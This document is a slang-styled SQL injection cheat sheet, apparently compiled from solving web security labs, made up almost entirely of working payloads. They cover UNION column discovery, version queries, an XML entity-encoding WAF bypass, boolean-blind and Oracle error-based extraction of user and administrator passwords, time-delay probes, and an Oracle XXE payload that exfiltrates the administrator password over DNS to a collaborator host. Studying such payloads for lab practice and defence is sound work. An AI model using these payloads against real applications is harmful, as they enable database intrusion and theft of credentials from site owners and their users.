# 🌶️ SQLi Payload Cheat Sheet: DBs Folded fr fr

A quick-reference cheat sheet of the exact SQL injection payloads, conditional statements, and XML bypasses I documented while solving these labs. Safe to use for quick reference during testing and learning!

---

## 1. 🔍 Basic Recon & Probing (Finding Column Counts)
Before executing a UNION attack, use these to determine the query's structure:

### 📊 Column Discovery via ORDER BY
Increment `N` until the page throws an error or breaks:
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
```

### 🧩 Column Discovery via UNION SELECT
Ensure the number of `null` values matches the column count:
```sql
' UNION SELECT null--
' UNION SELECT null,null--
' UNION SELECT null,null,null--
```
*Note: Oracle requires a mandatory `FROM` clause, so append `FROM dual`:*
```sql
' UNION SELECT null FROM dual--
' UNION SELECT null,null FROM dual--
```

---

## 2. 🔠 String Concatenation & Database Versions
Different database engines use different operators for combining columns and checking database versions:

### 🔗 String Concatenation
*   **PostgreSQL / Oracle:** `username || ':' || password`
*   **MySQL:** `CONCAT(username, ':', password)`
*   **SQL Server:** `username + ':' + password`

### ℹ️ Querying Database Versions
*   **PostgreSQL:** `' UNION SELECT version(), null--`
*   **MySQL:** `' UNION SELECT @@version, null#`
*   **SQL Server:** `' UNION SELECT @@version, null--`
*   **Oracle:** `' UNION SELECT banner, null FROM v$version--`

---

## 3. 🛡️ Bypassing WAFs & Filters (WAF Caught Lacking)
When the WAF thinks it's safe because it blocks space or standard keywords:

### 🧩 HTML/XML Entity Encoding (XML Bypass)
*   **The Hack:** Hack Vector extension encoding inside XML parameters:
    ```xml
    <storeId><@html_entities>
    1 union select password from users
    </@html_entities></storeId>
    ```

---

## 4. 🦇 Blind SQL Injection (Inferential Rizz)
When the page is quiet but the database is leaking details:

### 📊 Boolean-Based Schema Mapping (MySQL)
*   **Table Count:**
    ```sql
    1' and (select count(table_name) from information_schema.tables where table_schema=database())>1#
    ```
*   **Table Substring Probing:**
    ```sql
    1' and substring((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='a'#
    ```
*   **Column Count:**
    ```sql
    1' and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users' limit 0,1)>'1'#
    ```
*   **Exfiltration Length Check:**
    ```sql
    1' and length((select group_concat(concat(user,0x2d,password)) from users))>200#
    ```
*   **Master Concatenated Character Exfiltration:**
    ```sql
    1' AND SUBSTRING((SELECT GROUP_CONCAT(concat(user,0x2d,password)) FROM users), 1, 1) = 'a' -- +
    ```

---

## 5. 💥 Error-Based Blind (Divide and Conquer)
When you have to break the backend to get the answers:

### 🛑 Oracle Divide-by-Zero Conditional Error
*   **The Hack:** Force a database error on `TRUE` conditions using a case statement and `1/0` division.
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
    ```
*   **Probing Char-by-Char:**
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
    ```

---

## 📡 6. Out-of-Band Exfiltration (DNS Rizz)
When the database is locked inside a separate thread and you have to force it to call home:

### 🦉 Oracle XXE DNS Trigger
*   **The Hack:** Combining dynamic string concatenation with Oracle's XML functions to trigger a DNS resolution containing the flag back to your host.
    ```sql
    x'+UNION+SELECT+EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">%remote;]>'),'/l')+FROM+dual--
    ```

---

## ⏱️ 7. Time-Based / Delay SQL Injection
When the application returns identical responses but executes queries synchronously:

*   **PostgreSQL (Trigger 10s sleep):**
    ```sql
    '; SELECT pg_sleep(10)--
    ```
*   **MySQL (Trigger 10s sleep):**
    ```sql
    ' OR sleep(10)#
    ```
*   **SQL Server (Trigger 10s sleep):**
    ```sql
    '; WAITFOR DELAY '0:0:10'--
    ```
*   **Oracle (Trigger 10s sleep):**
    ```sql
    '||dbms_pipe.receive_message('a',10)--
    ```
